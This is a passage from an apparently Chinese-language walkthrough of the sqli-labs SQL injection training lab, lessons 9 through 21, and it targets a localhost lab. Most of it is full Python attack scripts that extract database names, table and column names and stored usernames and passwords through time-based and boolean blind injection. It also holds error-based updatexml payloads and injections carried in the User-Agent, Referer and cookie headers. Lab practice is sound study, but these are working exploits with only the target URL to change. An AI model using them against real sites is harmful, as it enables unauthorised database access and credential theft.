            break
        i+=1
    return i

def GuessTBNameLenth(n, name):
    print '[+]Guessing TableName Length'
    i = 1
    while 1:
        s = clock()
        r = get("http://localhost/sqllab/Less-9/?id=1' and ascii(SUBSTR((SELECT TABLE_NAME FROM INFORMATION_SCHEMA.tables where TABLE_SCHEMA ='%s' limit %d,1),%d,1))  and sleep(2)--+" %(name,n,i))
        html = r.text
        if clock()-s < 1.5:
            print '  [-]The TableName Lenth is', i-1
            return i-1
        i+=1

def GuessTBsNames(num, DBName):
    TBsNames = []
    for no in range(num):
        name = ''
        length = GuessTBNameLenth(no, DBName)
        print '  [-]Guessing Table Name'
        for i in xrange(length):
            for n in xrange(127):
                s = clock()
                r = get("http://localhost/sqllab/Less-9/?id=1' and ascii(SUBSTR((SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES where TABLE_SCHEMA ='%s' limit %d,1),%d,1))='%d'  and sleep(2)--+" %(DBName,no,i+1,n))
                html = r.text
                if clock()-s > 1.5:
                    name += chr(n)
                    print '    [-]', name
                    break
        TBsNames.append(name)
    print '  [-]All Tables Names is:', TBsNames
    return TBsNames

def GuessCLMNum(tname,dname):
    print '[+]Guessing Colunms num'
    i = 0
    while 1:
        s = clock()
        r = get("http://localhost/sqllab/Less-9/?id=1' and %d=(SELECT count(COLUMN_NAME) FROM INFORMATION_SCHEMA.COLUMNS where TABLE_NAME ='%s' and TABLE_SCHEMA='%s')  and sleep(2)--+" %(i,tname,dname))
        html = r.text
        if clock()-s > 1.5:
            print '  [-]The Colunm num is', i
            return i
        i+=1

def GuessCLMLen(cnum, tname, dname):
    i = 1
    while 1:
        s = clock()
        r = get("http://localhost/sqllab/Less-9/?id=1' and ascii(SUBSTR((SELECT COLUMN_NAME FROM INFORMATION_SCHEMA.COLUMNS where TABLE_NAME ='%s'  and TABLE_SCHEMA='%s' limit %d,1),%d,1))  and sleep(2)--+" %(tname,dname,cnum,i))
        html = r.text
        if clock()-s < 1.5:
            print '  [-]The Colunm Lenth is', i-1
            return i-1
        i+=1

def GuessCLMName(DBName, TNames):
    for tname in TNames:
        print '[+]Guessing Colunms for', tname
        CLMNames = []
        for cnum in range(GuessCLMNum(tname,DBName)):
            length = GuessCLMLen(cnum, tname, DBName)
            name = ''
            for i in xrange(length):
                for n in xrange(127):
                    s = clock()
                    r = get("http://localhost/sqllab/Less-9/?id=1' and ascii(SUBSTR((SELECT COLUMN_NAME FROM INFORMATION_SCHEMA.COLUMNS where TABLE_NAME ='%s' and TABLE_SCHEMA='%s' limit %d,1),%d,1))='%d'  and sleep(2)--+" %(tname,DBName,cnum,i+1,n))
                    html = r.text
                    if clock()-s > 1.5:
                        name += chr(n)
                        print '    [-]', name
                        break

            data = GuessDatas(DBName, tname, name)
            CLMNames.append(name)
        print '  [-]The Colunms are',CLMNames

def GuessDatasnum(dname, tname, cname):
    i = 0
    while 1:
        s = clock()
        r = get("http://localhost/sqllab/Less-9/?id=1' and %d=(SELECT count(%s) FROM %s.%s)  and sleep(2)--+" %(i,cname,dname,tname))
        html = r.text
        if clock()-s > 1.5:
            print '  [-]The Datas num is', i
            return i
        i+=1

def GuessDataLen(dname, tname, cname, n):
    print '    [-]Guessing data length'
    i = 1
    while 1:
        s = clock()
        r = get("http://localhost/sqllab/Less-9/?id=1' and ascii(SUBSTR((SELECT %s FROM %s.%s limit %d,1),%d,1))  and sleep(2)--+" %(cname, dname, tname, n, i))
        html = r.text
        if clock()-s < 1.5:
            print '  [-]The Data Lenth is', i-1
            return i-1
        i+=1

def GuessDatas(dname, tname, cname):
    datanum = GuessDatasnum(dname, tname, cname)
    Data = []
    for no in range(datanum):
        length = GuessDataLen(dname, tname, cname, no)
        print '    [-]Guessing data'
        name = ''
        for i in xrange(length):
            for n in xrange(127):
                while 1:
                    s = clock()
                    try:
                        r = get("http://localhost/sqllab/Less-9/?id=1' and ascii(SUBSTR((SELECT %s FROM %s.%s limit %d,1),%d,1))='%d'  and sleep(2)--+" %(cname, dname, tname, no,i+1,n))
                        break
                    except:
                        print 'Relaxing...'
                html = r.text
                if clock()-s > 1.5:
                    name += chr(n)
                    print '    [-]', name
                    break
        Data.append(name)
    print '  [-]All Datas of %s is:' %cname, Data
    return Data

DBLength = GuessDBLength()
DBName = GuessDBName(DBLength)
print
TBsNum = GuessTBsNum(DBName)
TBsNames = GuessTBsNames(TBsNum, DBName)
print
GuessCLMName(DBName, TBsNames)
print '[!]All Done!'
```

## Day10-Less10

### 分析

```
同 9
只是单引号改双引号
```

### 代码

````python
from requests import get
from time import *

def GuessDBLength():
    print '[+]Guessing DBLength'
    i = 0
    while 1:
        s = clock()
        r = get("http://localhost/sqllab/Less-10/?id=1\" and length(database())=%d  and sleep(2)--+" %i)
        html = r.text
        if clock()-s > 1.5:
            print '  [-]The DatabaseNameLength is', i
            return i
        i+=1

def GuessDBName(length):
    print '[+]Guessing DBName'
    name = ''
    for i in xrange(length):
        for n in xrange(127):
            s = clock()
            r = get("http://localhost/sqllab/Less-10/?id=1\" and ascii(SUBSTR(database(),%d,1))='%d' and sleep(2)--+" %(i+1,n))
            html = r.text
            if clock()-s > 1.5:
                name += chr(n)
                print '  [-]', name
                break
    print '  [-]DBName is:', name
    return name

def GuessTBsNum(name):
    print '[+]Guessing Tables num'
    i = 0
    while 1:
        s = clock()
        r = get("http://localhost/sqllab/Less-10/?id=1\" and %d=(SELECT count(TABLE_NAME) FROM INFORMATION_SCHEMA.TABLES where TABLE_SCHEMA ='%s')  and sleep(2)--+" %(i,name))
        html = r.text
        if clock()-s > 1.5:
            print '  [-]The Tables num is', i
            break
        i+=1
    return i

def GuessTBNameLenth(n, name):
    print '[+]Guessing TableName Length'
    i = 1
    while 1:
        s = clock()
        r = get("http://localhost/sqllab/Less-10/?id=1\" and ascii(SUBSTR((SELECT TABLE_NAME FROM INFORMATION_SCHEMA.tables where TABLE_SCHEMA ='%s' limit %d,1),%d,1))  and sleep(2)--+" %(name,n,i))
        html = r.text
        if clock()-s < 1.5:
            print '  [-]The TableName Lenth is', i-1
            return i-1
        i+=1

def GuessTBsNames(num, DBName):
    TBsNames = []
    for no in range(num):
        name = ''
        length = GuessTBNameLenth(no, DBName)
        print '  [-]Guessing Table Name'
        for i in xrange(length):
            for n in xrange(127):
                s = clock()
                r = get("http://localhost/sqllab/Less-10/?id=1\" and ascii(SUBSTR((SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES where TABLE_SCHEMA ='%s' limit %d,1),%d,1))='%d'  and sleep(2)--+" %(DBName,no,i+1,n))
                html = r.text
                if clock()-s > 1.5:
                    name += chr(n)
                    print '    [-]', name
                    break
        TBsNames.append(name)
    print '  [-]All Tables Names is:', TBsNames
    return TBsNames

def GuessCLMNum(tname,dname):
    print '[+]Guessing Colunms num'
    i = 0
    while 1:
        s = clock()
        r = get("http://localhost/sqllab/Less-10/?id=1\" and %d=(SELECT count(COLUMN_NAME) FROM INFORMATION_SCHEMA.COLUMNS where TABLE_NAME ='%s' and TABLE_SCHEMA='%s')  and sleep(2)--+" %(i,tname,dname))
        html = r.text
        if clock()-s > 1.5:
            print '  [-]The Colunm num is', i
            return i
        i+=1

def GuessCLMLen(cnum, tname, dname):
    i = 1
    while 1:
        s = clock()
        r = get("http://localhost/sqllab/Less-10/?id=1\" and ascii(SUBSTR((SELECT COLUMN_NAME FROM INFORMATION_SCHEMA.COLUMNS where TABLE_NAME ='%s'  and TABLE_SCHEMA='%s' limit %d,1),%d,1))  and sleep(2)--+" %(tname,dname,cnum,i))
        html = r.text
        if clock()-s < 1.5:
            print '  [-]The Colunm Lenth is', i-1
            return i-1
        i+=1

def GuessCLMName(DBName, TNames):
    for tname in TNames:
        print '[+]Guessing Colunms for', tname
        CLMNames = []
        for cnum in range(GuessCLMNum(tname,DBName)):
            length = GuessCLMLen(cnum, tname, DBName)
            name = ''
            for i in xrange(length):
                for n in xrange(127):
                    s = clock()
                    r = get("http://localhost/sqllab/Less-10/?id=1\" and ascii(SUBSTR((SELECT COLUMN_NAME FROM INFORMATION_SCHEMA.COLUMNS where TABLE_NAME ='%s' and TABLE_SCHEMA='%s' limit %d,1),%d,1))='%d'  and sleep(2)--+" %(tname,DBName,cnum,i+1,n))
                    html = r.text
                    if clock()-s > 1.5:
                        name += chr(n)
                        print '    [-]', name
                        break

            data = GuessDatas(DBName, tname, name)
            CLMNames.append(name)
        print '  [-]The Colunms are',CLMNames

def GuessDatasnum(dname, tname, cname):
    i = 0
    while 1:
        s = clock()
        r = get("http://localhost/sqllab/Less-10/?id=1\" and %d=(SELECT count(%s) FROM %s.%s)  and sleep(2)--+" %(i,cname,dname,tname))
        html = r.text
        if clock()-s > 1.5:
            print '  [-]The Datas num is', i
            return i
        i+=1

def GuessDataLen(dname, tname, cname, n):
    print '    [-]Guessing data length'
    i = 1
    while 1:
        s = clock()
        r = get("http://localhost/sqllab/Less-10/?id=1\" and ascii(SUBSTR((SELECT %s FROM %s.%s limit %d,1),%d,1))  and sleep(2)--+" %(cname, dname, tname, n, i))
        html = r.text
        if clock()-s < 1.5:
            print '  [-]The Data Lenth is', i-1
            return i-1
        i+=1

def GuessDatas(dname, tname, cname):
    datanum = GuessDatasnum(dname, tname, cname)
    Data = []
    for no in range(datanum):
        length = GuessDataLen(dname, tname, cname, no)
        print '    [-]Guessing data'
        name = ''
        for i in xrange(length):
            for n in xrange(127):
                while 1:
                    s = clock()
                    try:
                        r = get("http://localhost/sqllab/Less-10/?id=1\" and ascii(SUBSTR((SELECT %s FROM %s.%s limit %d,1),%d,1))='%d'  and sleep(2)--+" %(cname, dname, tname, no,i+1,n))
                        break
                    except:
                        print 'Relaxing...'
                html = r.text
                if clock()-s > 1.5:
                    name += chr(n)
                    print '    [-]', name
                    break
        Data.append(name)
    print '  [-]All Datas of %s is:' %cname, Data
    return Data

s = clock()
DBLength = GuessDBLength()
DBName = GuessDBName(DBLength)
print
TBsNum = GuessTBsNum(DBName)
TBsNames = GuessTBsNames(TBsNum, DBName)
print
GuessCLMName(DBName, TBsNames)
print '[!]All Done!'
print '[!]Timer', round(clock()-s,2),'s'```

## Day11-Less11
### 分析
````

select XX,XX,XX from XX where username = '\(uname' and password = '\)passwd'
1' group by 3#
报错

select XX,XX from XX where username = '\(uname' and password = '\)passwd'

Username：' or 1 limit 1,2#
Password：(任意)

```clean
## Day12-Less12
### 分析
```

select XX,XX,XX from XX where username = ("\(uname") and password = ("\)passwd")
1") group by 3#
报错

select XX,XX from XX where username = ("\(uname") and password = ("\)passwd")

Username：") or 1 limit 1,2#
Password：(任意)

```clean
## Day13-Less13
### 分析
```

select XX,XX from XX where username = ('\(uname') and password = ('\)passwd')

') union select 1,2 from INFORMATION_SCHEMA.tables where updatexml(1,concat('*',(select username from security.users limit 0,1),'*',(select password from security.users limit 0,1)),1) #

```clean
## Day14-Less14
### 分析
```

select XX,XX from XX where username = "\(uname" and password = "\)passwd"

" union select 1,2 from INFORMATION_SCHEMA.tables where updatexml(1,concat('*',(select username from security.users limit 0,1),'*',(select password from security.users limit 0,1)),1) #

```clean
## Day15-Less15
### 分析
```

select XX,XX from XX where username = '\(uname' and password = '\)passwd'
1' or 1 #

````routeros
### 代码
```python
from requests import post

def GuessDBLength():
    print '[+]Guessing DBLength'
    i = 0
    while 1:
        payload = {'uname': "0' or length(database())=%d#" %i, 'passwd': ''}
        r = post("http://localhost/sqllab/Less-15/",data=payload)
        html = r.text
        if 'flag.jpg' in html:
            print '  [-]The DatabaseNameLength is', i
            return i
        i+=1

def GuessDBName(length):
    print '[+]Guessing DBName'
    name = ''
    for i in xrange(length):
        for n in xrange(127):
            payload = {'uname': "0' or ascii(SUBSTR(database(),%d,1))='%d'#" %(i+1,n), 'passwd': ''}
            r = post("http://localhost/sqllab/Less-15/",data=payload)
            html = r.text
            if 'flag.jpg' in html:
                name += chr(n)
                print '  [-]', name
                break
    print '  [-]DBName is:', name
    return name

def GuessTBsNum(name):
    print '[+]Guessing Tables num'
    i = 0
    while 1:
        payload = {'uname': "' or %d=(SELECT count(TABLE_NAME) FROM INFORMATION_SCHEMA.TABLES where TABLE_SCHEMA ='%s') #" %(i,name), 'passwd': ''}
        r = post("http://localhost/sqllab/Less-15/",data=payload)
        html = r.text
        if 'flag.jpg' in html:
            print '  [-]The Tables num is', i
            break
        i+=1
    return i

def GuessTBNameLenth(n, name):
    print '[+]Guessing TableName Length'
    i = 1
    while 1:
        payload = {'uname': "' or ascii(SUBSTR((SELECT TABLE_NAME FROM INFORMATION_SCHEMA.tables where TABLE_SCHEMA ='%s' limit %d,1),%d,1)) #" %(name,n,i), 'passwd': ''}
        r = post("http://localhost/sqllab/Less-15/",data=payload)
        html = r.text
        if 'flag.jpg' not in html:
            print '  [-]The TableName Lenth is', i-1
            return i-1
        i+=1

def GuessTBsNames(num, DBName):
    TBsNames = []
    for no in range(num):
        name = ''
        length = GuessTBNameLenth(no, DBName)
        print '  [-]Guessing Table Name'
        for i in xrange(length):
            for n in xrange(127):
                payload = {'uname': "' or ascii(SUBSTR((SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES where TABLE_SCHEMA ='%s' limit %d,1),%d,1))='%d' #" %(DBName,no,i+1,n), 'passwd': ''}
                r = post("http://localhost/sqllab/Less-15/",data=payload)
                html = r.text
                if 'flag.jpg' in html:
                    name += chr(n)
                    print '    [-]', name
                    break
        TBsNames.append(name)
    print '  [-]All Tables Names is:', TBsNames
    return TBsNames

def GuessCLMNum(tname,dname):
    print '[+]Guessing Colunms num'
    i = 0
    while 1:
        payload = {'uname': "' or %d=(SELECT count(COLUMN_NAME) FROM INFORMATION_SCHEMA.COLUMNS where TABLE_NAME ='%s' and TABLE_SCHEMA='%s') #" %(i,tname,dname), 'passwd': ''}
        r = post("http://localhost/sqllab/Less-15/",data=payload)
        html = r.text
        if 'flag.jpg' in html:
            print '  [-]The Colunm num is', i
            return i
        i+=1

def GuessCLMLen(cnum, tname, dname):
    i = 1
    while 1:
        payload = {'uname': "' or ascii(SUBSTR((SELECT COLUMN_NAME FROM INFORMATION_SCHEMA.COLUMNS where TABLE_NAME ='%s'  and TABLE_SCHEMA='%s' limit %d,1),%d,1)) #" %(tname,dname,cnum,i), 'passwd': ''}
        r = post("http://localhost/sqllab/Less-15/",data=payload)
        html = r.text
        if 'flag.jpg' not in html:
            print '  [-]The Colunm Lenth is', i-1
            return i-1
        i+=1

def GuessCLMName(DBName, TNames):
    for tname in TNames:
        print '[+]Guessing Colunms for', tname
        CLMNames = []
        for cnum in range(GuessCLMNum(tname,DBName)):
            length = GuessCLMLen(cnum, tname, DBName)
            name = ''
            for i in xrange(length):
                for n in xrange(127):
                    payload = {'uname': "' or ascii(SUBSTR((SELECT COLUMN_NAME FROM INFORMATION_SCHEMA.COLUMNS where TABLE_NAME ='%s' and TABLE_SCHEMA='%s' limit %d,1),%d,1))='%d' #" %(tname,DBName,cnum,i+1,n), 'passwd': ''}
                    r = post("http://localhost/sqllab/Less-15/",data=payload)
                    html = r.text
                    if 'flag.jpg' in html:
                        name += chr(n)
                        print '    [-]', name
                        break

            data = GuessDatas(DBName, tname, name)
            CLMNames.append(name)
        print '  [-]The Colunms are',CLMNames

def GuessDatasnum(dname, tname, cname):
    i = 0
    while 1:
        payload = {'uname': "' or %d=(SELECT count(%s) FROM %s.%s) #" %(i,cname,dname,tname), 'passwd': ''}
        r = post("http://localhost/sqllab/Less-15/?id=",data=payload)
        html = r.text
        if 'flag.jpg' in html:
            print '  [-]The Datas num is', i
            return i
        i+=1

def GuessDataLen(dname, tname, cname, n):
    print '    [-]Guessing data length'
    i = 1
    while 1:
        payload = {'uname': "' or ascii(SUBSTR((SELECT %s FROM %s.%s limit %d,1),%d,1)) #" %(cname, dname, tname, n, i), 'passwd': ''}
        r = post("http://localhost/sqllab/Less-15/",data=payload)
        html = r.text
        if 'flag.jpg' not in html:
            print '  [-]The Data Lenth is', i-1
            return i-1
        i+=1

def GuessDatas(dname, tname, cname):
    datanum = GuessDatasnum(dname, tname, cname)
    Data = []
    for no in range(datanum):
        length = GuessDataLen(dname, tname, cname, no)
        print '    [-]Guessing data'
        name = ''
        for i in xrange(length):
            for n in xrange(127):
                while 1:
                    try:
                        payload = {'uname': "' or ascii(SUBSTR((SELECT %s FROM %s.%s limit %d,1),%d,1))='%d' #" %(cname, dname, tname, no,i+1,n), 'passwd': ''}
                        r = post("http://localhost/sqllab/Less-15/",data=payload)
                        break
                    except:
                        print 'Relaxing...'
                html = r.text
                if 'flag.jpg' in html:
                    name += chr(n)
                    print '    [-]', name
                    break
        Data.append(name)
    print '  [-]All Datas of %s is:' %cname, Data
    return Data

DBLength = GuessDBLength()
DBName = GuessDBName(DBLength)
print
TBsNum = GuessTBsNum(DBName)
TBsNames = GuessTBsNames(TBsNum, DBName)
print
GuessCLMName(DBName, TBsNames)
print '[!]All Done!'
````

## Day16-Less16

### 分析

```n1ql
select XX,XX from XX where username = ("$uname") and password = ("$passwd")

1") or 1#

1") or 1 union select 1,sleep(2) from (select 1,2) as Troy where length(database())=8#
1") or 1 union select 1,sleep(2) from (select 1,2) as Troy where ascii(SUBSTR(database(),1,1))=115#
```

### 代码

````python
from requests import post
from time import *

def GuessDBLength():
    print '[+]Guessing DBLength'
    i = 0
    while 1:
        s = clock()
        payload = {'uname': '1") or 1 union select 1,sleep(2) from (select 1,2) as Troy where length(database())=%d#' %i, 'passwd': ''}
        r = post("http://localhost/sqllab/Less-16/",data=payload)

        if clock()-s > 1.5:
            print '  [-]The DatabaseNameLength is', i
            return i
        i+=1

def GuessDBName(length):
    print '[+]Guessing DBName'
    name = ''
    for i in xrange(length):
        for n in xrange(127):
            s = clock()
            payload = {'uname': "1\") or 1 union select 1,sleep(2) from (select 1,2) as Troy where ascii(SUBSTR(database(),%d,1))='%d'#" %(i+1,n), 'passwd': ''}
            r = post("http://localhost/sqllab/Less-16/",data=payload)

            if clock()-s > 1.5:
                name += chr(n)
                print '  [-]', name
                break
    print '  [-]DBName is:', name
    return name

def GuessTBsNum(name):
    print '[+]Guessing Tables num'
    i = 0
    while 1:
        s = clock()
        payload = {'uname': "1\") or 1 union select 1,sleep(2) from (select 1,2) as Troy where %d=(SELECT count(TABLE_NAME) FROM INFORMATION_SCHEMA.TABLES where TABLE_SCHEMA ='%s') #" %(i,name), 'passwd': ''}
        r = post("http://localhost/sqllab/Less-16/",data=payload)

        if clock()-s > 1.5:
            print '  [-]The Tables num is', i
            break
        i+=1
    return i

def GuessTBNameLenth(n, name):
    print '[+]Guessing TableName Length'
    i = 1
    while 1:
        s = clock()
        payload = {'uname': "1\") or 1 union select 1,sleep(2) from (select 1,2) as Troy where ascii(SUBSTR((SELECT TABLE_NAME FROM INFORMATION_SCHEMA.tables where TABLE_SCHEMA ='%s' limit %d,1),%d,1)) #" %(name,n,i), 'passwd': ''}
        r = post("http://localhost/sqllab/Less-16/",data=payload)

        if clock()-s < 1.5:
            print '  [-]The TableName Lenth is', i-1
            return i-1
        i+=1

def GuessTBsNames(num, DBName):
    TBsNames = []
    for no in range(num):
        name = ''
        length = GuessTBNameLenth(no, DBName)
        print '  [-]Guessing Table Name'
        for i in xrange(length):
            for n in xrange(127):
                s = clock()
                payload = {'uname': "1\") or 1 union select 1,sleep(2) from (select 1,2) as Troy where ascii(SUBSTR((SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES where TABLE_SCHEMA ='%s' limit %d,1),%d,1))='%d' #" %(DBName,no,i+1,n), 'passwd': ''}
                r = post("http://localhost/sqllab/Less-16/",data=payload)

                if clock()-s > 1.5:
                    name += chr(n)
                    print '    [-]', name
                    break
        TBsNames.append(name)
    print '  [-]All Tables Names is:', TBsNames
    return TBsNames

def GuessCLMNum(tname,dname):
    print '[+]Guessing Colunms num'
    i = 0
    while 1:
        s = clock()
        payload = {'uname': "1\") or 1 union select 1,sleep(2) from (select 1,2) as Troy where %d=(SELECT count(COLUMN_NAME) FROM INFORMATION_SCHEMA.COLUMNS where TABLE_NAME ='%s' and TABLE_SCHEMA='%s') #" %(i,tname,dname), 'passwd': ''}
        r = post("http://localhost/sqllab/Less-16/",data=payload)

        if clock()-s > 1.5:
            print '  [-]The Colunm num is', i
            return i
        i+=1

def GuessCLMLen(cnum, tname, dname):
    i = 1
    while 1:
        s = clock()
        payload = {'uname': "1\") or 1 union select 1,sleep(2) from (select 1,2) as Troy where ascii(SUBSTR((SELECT COLUMN_NAME FROM INFORMATION_SCHEMA.COLUMNS where TABLE_NAME ='%s'  and TABLE_SCHEMA='%s' limit %d,1),%d,1)) #" %(tname,dname,cnum,i), 'passwd': ''}
        r = post("http://localhost/sqllab/Less-16/",data=payload)

        if clock()-s < 1.5:
            print '  [-]The Colunm Lenth is', i-1
            return i-1
        i+=1

def GuessCLMName(DBName, TNames):
    for tname in TNames:
        print '[+]Guessing Colunms for', tname
        CLMNames = []
        for cnum in range(GuessCLMNum(tname,DBName)):
            length = GuessCLMLen(cnum, tname, DBName)
            name = ''
            for i in xrange(length):
                for n in xrange(127):
                    s = clock()
                    payload = {'uname': "1\") or 1 union select 1,sleep(2) from (select 1,2) as Troy where ascii(SUBSTR((SELECT COLUMN_NAME FROM INFORMATION_SCHEMA.COLUMNS where TABLE_NAME ='%s' and TABLE_SCHEMA='%s' limit %d,1),%d,1))='%d' #" %(tname,DBName,cnum,i+1,n), 'passwd': ''}
                    r = post("http://localhost/sqllab/Less-16/",data=payload)

                    if clock()-s > 1.5:
                        name += chr(n)
                        print '    [-]', name
                        break

            data = GuessDatas(DBName, tname, name)
            CLMNames.append(name)
        print '  [-]The Colunms are',CLMNames

def GuessDatasnum(dname, tname, cname):
    i = 0
    while 1:
        s = clock()
        payload = {'uname': "1\") or 1 union select 1,sleep(2) from (select 1,2) as Troy where %d=(SELECT count(%s) FROM %s.%s) #" %(i,cname,dname,tname), 'passwd': ''}
        r = post("http://localhost/sqllab/Less-16/?id=",data=payload)

        if clock()-s > 1.5:
            print '  [-]The Datas num is', i
            return i
        i+=1

def GuessDataLen(dname, tname, cname, n):
    print '    [-]Guessing data length'
    i = 1
    while 1:
        s = clock()
        payload = {'uname': "1\") or 1 union select 1,sleep(2) from (select 1,2) as Troy where ascii(SUBSTR((SELECT %s FROM %s.%s limit %d,1),%d,1)) #" %(cname, dname, tname, n, i), 'passwd': ''}
        r = post("http://localhost/sqllab/Less-16/",data=payload)

        if clock()-s < 1.5:
            print '  [-]The Data Lenth is', i-1
            return i-1
        i+=1

def GuessDatas(dname, tname, cname):
    datanum = GuessDatasnum(dname, tname, cname)
    Data = []
    for no in range(datanum):
        length = GuessDataLen(dname, tname, cname, no)
        print '    [-]Guessing data'
        name = ''
        for i in xrange(length):
            for n in xrange(127):
                while 1:
                    s = clock()
                    try:
                        payload = {'uname': "1\") or 1 union select 1,sleep(2) from (select 1,2) as Troy where ascii(SUBSTR((SELECT %s FROM %s.%s limit %d,1),%d,1))='%d' #" %(cname, dname, tname, no,i+1,n), 'passwd': ''}
                        r = post("http://localhost/sqllab/Less-16/",data=payload)
                        break
                    except:
                        print 'Relaxing...'

                if clock()-s > 1.5:
                    name += chr(n)
                    print '    [-]', name
                    break
        Data.append(name)
    print '  [-]All Datas of %s is:' %cname, Data
    return Data

s = clock()
DBLength = GuessDBLength()
DBName = GuessDBName(DBLength)
print
TBsNum = GuessTBsNum(DBName)
TBsNames = GuessTBsNames(TBsNum, DBName)
print
GuessCLMName(DBName, TBsNames)
print '[!]All Done!'
print '[!]Timer', round(clock()-s,2),'s'```

## Day17-Less17
### 分析
````

UPDATE table SET password = '' WHERE username = 'Dhakkan'

基于报错注入：
UPDATE users SET password = ''+(select updatexml(1,concat('*',(select*  from (select username from security.users limit 0,1)x),'*',(select*  from (select password from security.users limit 0,1)x)),1))+'' WHERE username = 'Dhakkan';

(通过子查询，使 select 的表更换一个名称，解决在同一语句中不能先 select 出同一表中的某些值，再 update 这个表的限制)
UPDATE users SET password = ''+(select 1 from (select 1) as a where updatexml(1,concat('*',(select username from security.users as x limit 0,1)),1))+'' WHERE username = 'Dhakkan';
会报错：
即"ERROR 1093 (HY000): You can't specify target table 'users' for update in FROM clause"

盲注也行：
基于时间
select(select case when length(database())=8 then sleep(1) else '1' end From ((select 1 as a) union (select 2 as b)) as c);
select(select if(length(database())=8,sleep(1),'1') From ((select 1 as a) union (select 2 as b)) as c);

或者基于正则

select(select 'a' REGEXP (case when length(database())=8 then '.*' else '*' end) From ((select 1 as a) union (select 2 as b)) as c);

即
UPDATE users SET password = ''+(select(select case when length(database())=8 then sleep(1) else '1' end From ((select 1 as a) union (select 2 as b)) as c))+'' WHERE username = 'Dhakkan';
或者
UPDATE users SET password = ''+(select(select 'a' REGEXP (case when length(database())=8 then '.*' else '*' end) From ((select 1 as a) union (select 2 as b)) as c))+'' WHERE username = 'Dhakkan';

UPDATE users SET password = ''+(select(select case when length(database())=8 then sleep(1) else '1' end From (select 1,2)))+'' WHERE username = 'Dhakkan';

from requests import *
pdata = {
'uname': "Dhakkan",
'passwd':"'+(select(select case when length(database())=8 then sleep(1) else '1' end From ((select 1 as a) union (select 2 as b)) as c))+'"
}
print post('http://localhost/sqllab/Less-17/', data = pdata).text

```clean
## Day18-Less18
### 分析
```

想做出这题，先得知道一组用户名与密码...
假设我们知道 Dhakkan 的密码为 dumbo。emmmmm 然后继续做

('','','')

x'
::1', 'Dhakkan')
('x'',' ::1','')

x' or 1
', '::1', 'Dhakkan')
('x' or 1 ','','')

('
')#
','','')
Column count doesn't match value count at row 1
(由于一个 SQL 执行语句，前面的字段与后面值的数目不一致)
INSERT INTO("useragent","ip","username") VALUES('','::1','Dhakkan');
->
INSERT INTO("useragent","ip","username") VALUES('')#','::1','Dhakkan');

('') or 1#','','')
or 1#', '::1', 'Dhakkan')
INSERT INTO("useragent","ip","username") VALUES('') or 1#','::1','Dhakkan');

INSERT INTO("useragent","ip","username") VALUES('
1' and (select sleep(1) from (select 1,2)x where length(database())=7) or '
','::1','Dhakkan');

us 注入：
时间
1' and (select sleep(1) from (select 1,2)x where length(database())=7) or '

报错
1' and (select (updatexml(1,concat('*',(select username from security.users limit 0,1),'*',(select password from security.users limit 0,1)),1)) from (select 1,2)x) or '

````n1ql
### 代码
```python
from requests import *

pdata = {
'uname':'Dhakkan',
'passwd':'dumbo'
}
headers = {
'User-Agent': "1' and (select (updatexml(1,concat('*',(select username from security.users limit 0,1),'*',(select password from security.users limit 0,1)),1)) from (select 1,2)x) or '",
}

print post('http://localhost/sqllab/Less-18/', headers = headers,data=pdata).text
````

## Day19-Less19

### 分析

```n1ql
想做出这题，先得知道一组用户名与密码...
假设我们知道 Dhakkan 的密码为 dumbo。emmmmm 然后继续做

('','')

x'
::1')
('x'','   ::1')

x' or 1
', '::1')
('x' or 1    ','::1')

('
')#
','','')
Column count doesn't match value count at row 1
(由于一个 SQL 执行语句，前面的字段与后面值的数目不一致)
INSERT INTO("referer","ip") VALUES('','::1');
->
INSERT INTO("referer","ip") VALUES('')#','::1');

('') or 1#','','')
or 1#', '::1')
INSERT INTO("referer","ip") VALUES('') or 1#','::1');

INSERT INTO("referer","ip") VALUES('
1' and (select sleep(1) from (select 1,2)x  where length(database())=7) or '
','::1');

us 注入：
时间
1' and (select sleep(1) from (select 1,2)x  where length(database())=7) or '

报错
1' and (select (updatexml(1,concat('*',(select username from security.users limit 0,1),'*',(select password from security.users limit 0,1)),1)) from (select 1,2)x) or '
```

### 代码

```python
from requests import *

pdata = {
'uname':'Dhakkan',
'passwd':'dumbo'
}
headers = {
'referer': "1' and (select (updatexml(1,concat('*',(select username from security.users limit 0,1),'*',(select password from security.users limit 0,1)),1)) from (select 1,2)x) or '"
}

print post('http://localhost/sqllab/Less-19/', headers = headers,data=pdata).text
```

## Day20-Less20

### 分析

```pgsql
select XX,XX from XXXX where username='$cookie' LIMIT 0,1
dhakkan'
'dhakkan'' LIMIT 0,1

select XX,XX from XXXX where username='
' or (select (updatexml(1,concat('*',(select username from security.users limit 0,1),'*',(select password from security.users limit 0,1)),1)) from (select 1,2)x)#
' LIMIT 0,1

比较简单
```

### 代码

```python
from requests import *

pdata = {
'uname':'Dhakkan',
'passwd':'dumbo'
}
u = "uname=' and (select (updatexml(1,concat('*',(select username from security.users limit 0,1),'*',(select password from security.users limit 0,1)),1)) from (select 1,2)x)#"
headers = {
'cookie': u+'; UM_distinctid=15db68de5331e6-0fcf1c23c85ccd-12646f4a-144000-15db68de534253; CNZZDATA1262026580=1159390564-1502004645-%7C1502024878; username-localhost-8888="2|1:0|10:1510795018|23:username-localhost-8888|44:NmRiN2Q4MWE2OTZhNGU3NDhmMjNhZWRkYjQ5YmZhOTQ=|959c6f4a2d8a84576742b1132668877b661cd90abae81fc711d382026152fcb0"; Pycharm-8eae623b=4803f404-6e14-4372-b6e4-df57d656fdb8'
}

print get('http://localhost/sqllab/Less-20/', headers = headers).text
```

## Day21-Less21

### 分析

```n1ql
b64encode("
troy'
")
->
'troy'') LIMIT 0,1

troy')

') or (select (updatexml(1,concat('*',(select username from security.users limit 0,1),'*',(select password from security.users limit 0,1)),1)) from (select 1,2)x)#
```

### 代码

```python
from requests import *
from base64 import *

pdata = {
'uname':'Dhakkan',
'passwd':'dumbo'
}

u = b64encode("') or (select (updatexml(1,concat('*',(select username from security.users limit 0,1),'*',(select password from security.users limit 0,1)),1)) from (select 1,2)x)#")
headers = {
